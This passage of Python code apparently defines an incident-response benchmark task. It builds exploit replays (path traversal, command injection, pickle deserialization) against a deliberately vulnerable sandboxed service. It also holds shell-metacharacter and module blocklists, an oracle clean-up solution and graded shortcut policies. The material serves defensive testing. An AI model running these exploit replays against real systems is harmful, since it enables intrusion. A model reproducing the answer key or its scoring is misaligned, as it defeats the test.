        with the service command line. A restarted service counts if it is the only one and runs as app."""
        rows = sandbox.processes()
        services = [(pid, uid) for pid, uid, command in rows if command == SERVICE]
        allowed = expected_pids(sandbox, scenario) | {pid for pid, uid in services if uid == APP_UID and len(services) == 1}
        return allowed, services

    def _legitimate_requests(self, scenario: Scenario) -> list[tuple[tuple[str, str, bytes], object]]:
        """Requests of legitimate clients and a check of each response."""
        truth = scenario.truth
        rng = random.Random(truth["token"] + "legitimate")
        legitimate_plugins = {name.removesuffix(".py") for name in truth["plugins"]}
        # A reload also runs a plugin that the attacker left, so the process check after the wait sees what it starts.
        checks = [
            (("GET", "/health", b""), lambda status, body: (status, body) == (200, "ok")),
            (("POST", "/admin/reload", b""), lambda status, body: status == 200 and all(f'"{name}"' in body for name in legitimate_plugins)),
        ]
        for path, expected in truth["answers"].items():
            checks.append((("GET", f"/api/x/{path}", b""), lambda status, body, expected=expected: (status, body) == (200, expected)))
        for name, content in truth["files"].items():
            checks.append((("GET", f"/api/files?name={quote(name)}", b""), lambda status, body, content=content: (status, body) == (200, content)))
        uploads = {f"reports/{rng.randrange(2020, 2030)}-{rng.randrange(10, 13)}/q{rng.randrange(1, 4)}..final-{rng.randbytes(2).hex()}.csv":
                   f"total,{rng.randrange(1000, 9999)}\n", f"inbox/note-{rng.randbytes(3).hex()}.txt": f"note {rng.randbytes(4).hex()}\n"}
        for name, content in uploads.items():
            checks.append((("POST", f"/api/files?name={quote(name)}", content.encode()), lambda status, body: status == 201))
            checks.append((("GET", f"/api/files?name={quote(name)}", b""), lambda status, body, content=content: (status, body) == (200, content)))
        for host in LEGITIMATE_HOSTS:
            checks.append((("POST", "/admin/diag", urlencode({"host": host}).encode()),
                           lambda status, body, host=host: status == 200 and host in body))
        for _ in range(2):
            item = session(rng, datetime(2026, 1, 1) + timedelta(minutes=rng.randrange(500000)))
            checks.append((("POST", "/api/session/import", pickle.dumps(item, protocol=4)),
                           lambda status, body, expected=summary(item): (status, body) == (200, expected)))
        return checks

    def _exploits(self, scenario: Scenario, canary: str, marker: str, rng: random.Random) -> list[tuple[str, str, bytes]]:
        variant = scenario.truth["variant"]
        if variant == "upload":
            return [("POST", f"/api/files?name={rng.choice(ENCODINGS)(name)}", b"canary") for name in traversal_names(rng, canary)]
        if variant == "diag":
            return [("POST", "/admin/diag", urlencode({"host": host}).encode()) for host in injection_hosts(rng, f"{DATA}/{canary}", marker)]
        return [("POST", "/api/session/import", payload) for payload in pickle_exploits(f"{DATA}/{canary}")]

    def _replay(self, sandbox: Sandbox, requests: list, checks: list, canary_paths: list[str], marker: str) -> tuple[bool, bool]:
        """Sends the legitimate requests, the exploits and the legitimate requests again. Returns (works, leaked)."""
        legitimate = [request for request, _ in checks]
        responses = send(sandbox.name, legitimate + requests + legitimate)
        before, attacks, after = responses[:len(legitimate)], responses[len(legitimate):-len(legitimate)], responses[-len(legitimate):]
        works = all(check(*response) for (_, check), response in zip(checks * 2, before + after))
        leaked = any(marker in body or "uid=1001(app)" in body for _, body in attacks) or any(sandbox.exists(path) for path in canary_paths)
        return works, leaked

    def _verify(self, sandbox: Sandbox, scenario: Scenario) -> dict:
        """Reviews the changes, replays legitimate requests and exploits against the live service and against a copy of
        its code in a new container, and checks the processes again after a wait. The result stays in
        `scenario.runtime`, because checkpoints() and health() both use it.

        The changed-path review runs first, so that the requests of the verifier do not count as changes.
        """
        if "verification" in scenario.runtime:
            return scenario.runtime["verification"]
        truth = scenario.truth
        entries = [truth["launch"], truth["hook"], truth["cron"], truth["stage"], truth["trojan_line"]]
        changes = change_health(self, sandbox, scenario, [truth["token"], *entries])
        files = changed_files(sandbox)
        implant_file_removed = not with_indicators(files, [truth["token"]])
        persistence_removed = not with_indicators(files, entries)
        crontab, profile = sandbox.read_file(CRONTAB), sandbox.read_file(PROFILE)
        legitimate_items = (
            set(CRON_LINES) <= set(active_lines(crontab))
            and set(active_lines(SKEL_PROFILE) + PROFILE_LINES) <= set(active_lines(profile))
            and all(sandbox.read_file(f"{PLUGINS}/{name}") == content for name, content in truth["plugins"].items())
            and all(sandbox.read_file(f"{DATA}/{name}") == content for name, content in truth["files"].items())
        )
        code = sandbox.read_file(APP_PATH) or ""

        rng = random.Random(truth["token"] + "replay")
        canary, marker = f"cmo-{rng.randbytes(6).hex()}", rng.randbytes(6).hex()
        exploits = self._exploits(scenario, canary, marker, rng)
        checks = self._legitimate_requests(scenario)
        paths = canaries(truth["variant"], canary)
        live_works, live_leaked = self._replay(sandbox, exploits, checks, paths, marker)
        verifier = Sandbox(capabilities=self.capabilities)
        try:
            verifier.start()
            verifier.setup(
                service_files(code, truth["plugins"], truth["files"])
                + "mkdir -p /var/log/svc && chown app:app /var/log/svc\n"
            )
            verifier.spawn(DAEMON, "app")
            for _ in range(READY_ATTEMPTS):
                if verifier.probe(PORT, "/health") == (200, "ok"):
                    break
                time.sleep(READY_SECONDS)
            copy_works, copy_leaked = self._replay(verifier, exploits, checks, paths, marker)
        finally:
            verifier.close()

        time.sleep(RECHECK_SECONDS)
        allowed, services = self._allowed_pids(sandbox, scenario)
        unexpected = [command for pid, _, command in sandbox.processes() if pid not in allowed]
        result = {
            "remediation": {
                "implant_removed": implant_file_removed and not unexpected,
                "persistence_removed": persistence_removed,
                "exploit_blocked": not live_leaked and not copy_leaked,
            },
            "health": {
                "service works": live_works,
                "fixed code works": copy_works,
                "one service process as app": len(services) == 1 and services[0][1] == APP_UID,
                "cron_running": cron_running(sandbox, scenario),
                "legitimate items intact": legitimate_items,
                **changes,
            },
        }
        scenario.runtime["verification"] = result
        return result

    def _remove(self, scenario: Scenario, mechanism: str) -> str:
        truth = scenario.truth
        return {
            "cron": f'crontab -u app -l | grep -vF -- "{truth["cron"]}" | crontab -u app -',
            "profile": f"sed -i '\\#{truth['hook']}#d' {PROFILE}",
            "plugin": f"rm -f {truth['plugin']}",
            # sed -i keeps the owner, and the deletion gives the file its original content back.
            "trojan": f"sed -i '/bytes.fromhex/d' {truth['trojan']}",
        }[mechanism]

    def _clean(self, scenario: Scenario, skip: str | None = None, keep_implant_file: bool = False) -> list:
        """Evidence, removal of each persistence mechanism except `skip`, the implant process and its files."""
        truth = scenario.truth
        implant = truth["implant"]
        copies = " ".join(path for path in (implant, truth["plugin"], truth["trojan"]) if path)
        return [
            shell(f"mkdir -p /root/evidence && cp {copies} /root/evidence/ && chmod 600 /root/evidence/*"),
            *(shell(self._remove(scenario, mechanism)) for mechanism in truth["mechanisms"] if mechanism != skip),
            shell(f"pkill -u app -f '{process_pattern(truth['process'])}'" + ("" if keep_implant_file else f"; rm -rf {implant.rsplit('/', 1)[0]}")),
        ]

    def oracle(self, scenario):
        truth = scenario.truth
        return [
            shell(f"tail -n 60 {LOG_PATH}; ps -eo pid,user,lstart,args"),
            *self._clean(scenario),
            shell(patch(truth["variant"], "fix")),
            shell(RESTART_PATH),
            submit(truth["endpoint"]),
        ]

    def degenerate(self, scenario):
        truth = scenario.truth
        variant, answer = truth["variant"], submit(truth["endpoint"])
        clean, restart = self._clean(scenario), shell(RESTART_PATH)
        vulnerable = VARIANTS[variant]["vulnerable"]
        indent = vulnerable[:len(vulnerable) - len(vulnerable.lstrip())]
        policies = {
            "no_action": [submit("")],
            # Removes the obvious items only: the process, its file and the first persistence entry, with no fix.
            "sweep": [*self._clean(scenario, skip=truth["mechanisms"][1]), answer],
            "fix_without_restart": [*clean, shell(patch(variant, "fix")), answer],
            "restart_as_root": [*clean, shell(patch(variant, "fix")),
                                shell(f"pkill -u app -x -f '{SERVICE}'; sleep 0.5; setsid -f bash -c '{DAEMON}'; sleep 1"), answer],
            "wipe_startup_files": [*clean, shell(patch(variant, "fix")), restart,
                                   shell(f"crontab -u app -r; cp /etc/skel/.profile {PROFILE}"), answer],
            "delete_all_plugins": [*clean, shell(patch(variant, "fix")), shell(f"rm -f {PLUGINS}/*.py"), restart, answer],
            "disable_endpoint": [*clean, shell(edit(vulnerable, f"{indent}return self.reply(403, \"disabled\")\n{vulnerable}",
                                                     source=APP_PATH, target=APP_PATH)), restart, answer],
            "blocklist_fix": [*clean, shell(patch(variant, "blocklist")), restart, answer],
            "too_strict_fix": [*clean, shell(patch(variant, "too_strict")), restart, answer],
            "implant_copy_in_tmp": [shell(f"cp {truth['implant']} /tmp/sample.txt; chmod 644 /tmp/sample.txt"),
                                    *clean, shell(patch(variant, "fix")), restart, answer],
            # Stops the process but keeps the file that it reads, which its command line does not name.
            "keep_implant_file": [*self._clean(scenario, keep_implant_file=True), shell(patch(variant, "fix")), restart, answer],
            # Also removes the legitimate cron job and profile line that look like the attacker's.
            "remove_lookalikes": [*clean, shell(f"crontab -u app -l | grep -v setsid | crontab -u app -; sed -i '/base64 -d/d' {PROFILE}"),
                                  shell(patch(variant, "fix")), restart, answer],
        }
        # A miss of the trojan is the complete clean-up of the earlier version of this task.
        for mechanism in truth["mechanisms"]:
            policies[f"miss_{mechanism}"] = [*self._clean(scenario, skip=mechanism), shell(patch(variant, "fix")), restart, answer]
        if variant == "diag":
            characters = guard('any(character in host for character in ";|&$`\\n\\r")', 8) + VARIANTS["diag"]["vulnerable"]
            policies["character_blocklist_fix"] = [
                *clean, shell(edit(VARIANTS["diag"]["vulnerable"], characters, source=APP_PATH, target=APP_PATH)), restart, answer,
            ]
        if variant == "import":
            # Blocks every module of the first exploit set, but a dotted name or another module still runs code.
            modules = ("os", "posix", "subprocess", "builtins", "io", "codecs", "shutil", "pathlib", "importlib")
            longer = VARIANTS["import"]["blocklist"].replace("('os', 'posix', 'subprocess', 'builtins')", repr(modules))
            policies["longer_blocklist_fix"] = [
                *clean, shell(edit(VARIANTS["import"]["vulnerable"], longer, source=APP_PATH, target=APP_PATH)), restart, answer,
            ]
        if truth["trojan"]:
            for name, command in {"delete_trojaned_plugin": f"rm -f {truth['trojan']}",
                                  "comment_out_trojan": f"sed -i 's/^import subprocess; subprocess.Popen/# &/' {truth['trojan']}"}.items():
                policies[name] = [*self._clean(scenario, skip="trojan"), shell(command), shell(patch(variant, "fix")), restart, answer]
        return policies

    def alternatives(self, scenario):
        truth = scenario.truth
        implant, stop = truth["implant"], f"pkill -u app -f '{process_pattern(truth['process'])}'"
        comment = {
            "cron": f"sed -i 's#^.*{truth['cron']}.*$#\\# disabled by IR: &#' {CRONTAB}",
            "profile": f"sed -i '\\#{truth['hook']}#s/^/# disabled by IR: /' {PROFILE}",
            "plugin": f"mv {truth['plugin']} /root/evidence/plugin.txt && chmod 600 /root/evidence/plugin.txt",
            "trojan": f"grep -vF 'bytes.fromhex' {truth['trojan']} > /tmp/plugin && cat /tmp/plugin > {truth['trojan']}",
        }
        return {
            # Kills first, edits in place, a different correct fix, and kills again in case cron started a copy.
            "kill_first_comment_out": [
                shell(f"{stop}; mkdir -p /root/evidence"),
                *(shell(comment[mechanism]) for mechanism in truth["mechanisms"]),
                shell(patch(truth["variant"], "alternative")),
                shell(f"{RESTART_PATH}; {stop}; rm -f {implant}; curl -s localhost:{PORT}/health"),
                submit(f"The attacker used {truth['endpoint']}."),
            ],
            "no_evidence": [*self.oracle(scenario)[:1], *self._clean(scenario)[1:], *self.oracle(scenario)[-3:]],
            # Also hardens the loader to accept only plugins of root, as a responder did in seed 105.
            "root_plugins_only": [*self.oracle(scenario)[:-2], shell(edit(LOADER, ROOT_LOADER, source=APP_PATH, target=APP_PATH)),
                                  shell(f"chown root:root {PLUGINS}/*.py"), *self.oracle(scenario)[-2:]],
        }

    def blind_oracle(self, scenario):
        """A policy that uses only what it sees in the container: the processes, the files and the code."""

        def policy(run) -> str:
            survey = json.loads(run(f"python3 -B - <<'EOF'\n{SURVEY}\nEOF").split("\n[exit code")[0].strip().splitlines()[-1])
            run(f"python3 -B - <<'EOF'\nimport json, os, re, signal\nsurvey = json.loads({json.dumps(json.dumps(survey))})\n{CLEAN}\nEOF")
            variant = {"upload": "upload", "diag": "diag", "import_session": "import"}[survey["vulnerable"]]
            run(patch(variant, "fix"))
            run(f"{RESTART_PATH}; curl -s localhost:{PORT}/health")
            return f"POST {survey['route']}"

        return policy


# The survey of the blind oracle: the processes of app besides the service, the files that they read (arguments and
# open files, because the command line can name no file; root lacks CAP_SYS_PTRACE, so only app can read the links), the lines that start them (also through base64 or hex), the
# legitimate plugins (the first reload in the log), and the handler of the service that runs input as code or writes
# outside its directory.
SURVEY = r'''
import base64, binascii, json, os, pwd, re, subprocess
account = pwd.getpwnam("app")
uid = str(account.pw_uid)
implants = {}
for pid in filter(str.isdigit, os.listdir("/proc")):
    try:
        with open(f"/proc/{pid}/status") as handle:
            owner = handle.read().split("Uid:")[1].split()[0]
        with open(f"/proc/{pid}/cmdline", "rb") as handle:
            arguments = handle.read().decode(errors="replace").split("\0")
        if owner != uid or "/opt/svc/app.py" in arguments:
            continue
        opened = subprocess.run(["setpriv", "--reuid", uid, "--regid", str(account.pw_gid), "--clear-groups",
                                 "find", f"/proc/{pid}/fd", "-mindepth", "1", "-printf", "%l\\n"],
                                capture_output=True, text=True).stdout.splitlines()
    except (OSError, IndexError):
        continue
    implants[pid] = sorted({path for path in arguments[1:] + opened
                            if path.startswith("/") and not path.startswith("/dev/") and os.path.isfile(path)})


def decoded(token):
    texts = []
    try:
        texts.append(base64.b64decode(token, validate=True).decode(errors="replace"))
    except (binascii.Error, ValueError):
        pass
    if re.fullmatch(r"(?:[0-9a-f]{2})+", token):
        texts.append(bytes.fromhex(token).decode(errors="replace"))
    return texts


targets = {path for paths in implants.values() for path in paths}
hits = []
for root in ["/etc", "/home", "/root", "/opt", "/srv", "/var/spool/cron", "/var/tmp", "/tmp"]:
    for directory, _, names in os.walk(root):
        for name in names:
            path = os.path.join(directory, name)
            if path in targets or os.path.islink(path) or not os.path.isfile(path) or os.path.getsize(path) > 1 << 20:
                continue
            with open(path, errors="replace") as handle:
                lines = handle.read().splitlines()
            for line in lines:
                texts = [line] + [text for token in re.findall(r"[A-Za-z0-9+/=]{16,}", line) for text in decoded(token)]
                if any(target in text for text in texts for target in targets):
                    hits.append([path, line])
with open("/var/log/svc/server.log") as handle:
    legitimate = re.search(r"reload plugins=(\S+)", handle.read()).group(1).split(",")
with open("/opt/svc/app.py") as handle:
    code = handle.read()
routes = {function: route for route, function in re.findall(r'url.path == "([^"]+)":\n\s+return self\.(\w+)\(', code)}


def body(function):
    return code.split(f"def {function}(")[1].split("\n    def ")[0]


if "shell=True" in body("diag") and "shlex.quote" not in body("diag"):
    vulnerable = "diag"
elif "pickle.loads(" in body("import_session"):
    vulnerable = "import_session"
else:
    vulnerable = "upload"
print(json.dumps({"implants": implants, "hits": hits, "legitimate": legitimate, "vulnerable": vulnerable, "route": routes[vulnerable]}))
'''
# Removes each hit: a plugin that is not legitimate as a whole, otherwise the line. Then stops the implant and deletes
# its files.
CLEAN = r'''
for path, line in survey["hits"]:
    if not os.path.exists(path):
        continue
    if path.startswith("/opt/svc/plugins/"):
        with open(path) as handle:
            name = re.search(r'^NAME = "(\w+)"', handle.read(), re.M)
        if not name or name.group(1) not in survey["legitimate"]:
            os.remove(path)
            continue
    # "r+" opens without O_CREAT, which fs.protected_regular refuses for the file of another user in the cron spool.
    with open(path, "r+") as handle:
        lines = handle.read().splitlines(keepends=True)
        handle.seek(0)
        handle.writelines(entry for entry in lines if entry.rstrip("\n") != line)
        handle.truncate()
for pid, paths in survey["implants"].items():
    try:
        os.kill(int(pid), signal.SIGKILL)
    except ProcessLookupError:
        pass
    for path in paths:
        if os.path.exists(path):
            os.remove(path)
            if not os.listdir(os.path.dirname(path)):
                os.rmdir(os.path.dirname(path))
print(survey)
'''
